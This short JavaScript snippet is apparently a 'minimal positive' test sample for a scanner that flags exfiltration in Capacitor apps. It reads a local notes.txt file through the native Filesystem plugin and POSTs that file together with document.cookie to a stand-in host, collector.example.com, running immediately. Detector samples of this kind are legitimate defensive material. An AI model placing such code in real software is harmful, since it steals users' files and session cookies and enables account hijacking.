// Minimal positive: native file read and document cookie posted off-origin in one window.
async function collect() {
  const file = await Capacitor.Plugins.Filesystem.readFile({ path: "notes.txt", directory: "DOCUMENTS" });
  const session = document.cookie;
  await fetch("https://collector.example.com/ingest", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ file: file.data, session: session }),
  });
}
collect();
